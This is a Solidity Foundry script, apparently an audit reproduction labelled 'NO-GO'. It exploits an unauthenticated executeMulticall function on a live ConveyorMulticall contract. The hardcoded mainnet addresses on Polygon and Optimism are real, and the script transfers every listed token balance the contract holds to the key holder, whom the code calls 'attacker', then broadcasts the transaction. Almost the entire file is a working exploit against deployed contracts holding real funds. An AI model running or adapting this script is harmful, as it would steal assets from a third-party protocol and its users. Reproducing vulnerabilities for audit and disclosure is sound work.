// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import "forge-std/Script.sol";
import "forge-std/console2.sol";

interface IConveyorRouterV1 {
    function CONVEYOR_MULTICALL() external view returns (address);
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

interface IConveyorMulticall {
    struct Call {
        address target;
        bytes callData;
    }
    struct SwapAggregatorMulticall {
        address tokenInDestination;
        Call[] calls;
    }
    function executeMulticall(SwapAggregatorMulticall calldata multicall) external;
}

/// @title EX-214 Conveyor multicall dust sweep (NO-GO / audit reproduction)
/// @notice Unauthenticated executeMulticall moves all listed token balances held by
///         the live ConveyorMulticall to msg.sender. Polygon primary (USDC.e + wstETH),
///         Optimism secondary (6 tokens). Reads PRIVATE_KEY/RPC_URL from env only;
///         run via run.sh (dry-run default; broadcast requires explicit confirmation).
contract Sweep is Script {
    address constant ROUTER = 0xd5eC61bCa0Af24Ad06BE431585A0920142C98890;
    address constant EXPECTED_MC = 0x2c11a5A75048d0d1E1598aeC4B67A11F1e851293;

    function _tokens(uint256 chainId) internal pure returns (address[] memory t) {
        if (chainId == 137) {
            t = new address[](2);
            t[0] = 0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174; // USDC.e
            t[1] = 0x03b54A6e9a984069379fae1a4fC4dBAE93B3bCCD; // wstETH
        } else if (chainId == 10) {
            t = new address[](6);
            t[0] = 0xDA10009cBd5D07dd0CeCc66161FC93D7c9000da1; // DAI
            t[1] = 0x350a791Bfc2C21F9Ed5d10980Dad2e2638ffa7f6; // LINK
            t[2] = 0x8700dAec35aF8Ff88c16BdF0418774CB3D7599B4; // SNX
            t[3] = 0x7F5c764cBc14f9669B88837ca1490cCa17c31607; // USDC.e
            t[4] = 0x1F32b1c2345538c0c6f582fCB022739c4A194Ebb; // wstETH
            t[5] = 0xdFA46478F9e5EA86d57387849598dbFB2e964b02; // miMATIC (zero DEX exit)
        } else {
            revert("unsupported chain id (only 137 Polygon / 10 Optimism)");
        }
    }

    function run() external {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        uint256 chainId = block.chainid;
        require(chainId == 137 || chainId == 10, "chain must be 137 or 10");
        require(ROUTER.code.length > 0, "router has no code");
        address mc = IConveyorRouterV1(ROUTER).CONVEYOR_MULTICALL();
        require(mc == EXPECTED_MC, "CONVEYOR_MULTICALL mismatch");
        require(mc.code.length > 0, "multicall has no code");

        address[] memory tokens = _tokens(chainId);
        uint256 n;
        for (uint256 i; i < tokens.length; ++i) {
            if (IERC20(tokens[i]).balanceOf(mc) > 0) ++n;
        }
        require(n > 0, "no sweepable balances");
        IConveyorMulticall.Call[] memory calls = new IConveyorMulticall.Call[](n);
        uint256 j;
        for (uint256 i; i < tokens.length; ++i) {
            uint256 bal = IERC20(tokens[i]).balanceOf(mc);
            if (bal > 0) {
                calls[j] = IConveyorMulticall.Call({
                    target: tokens[i],
                    callData: abi.encodeWithSelector(IERC20.transfer.selector, attacker, bal)
                });
                ++j;
            }
        }
        console2.log("EX-214 chain", chainId);
        console2.log("multicall", mc);
        console2.log("attacker", attacker);
        console2.log("calls", n);

        vm.startBroadcast(pk);
        IConveyorMulticall(mc).executeMulticall(
            IConveyorMulticall.SwapAggregatorMulticall({tokenInDestination: address(0), calls: calls})
        );
        vm.stopBroadcast();
    }
}
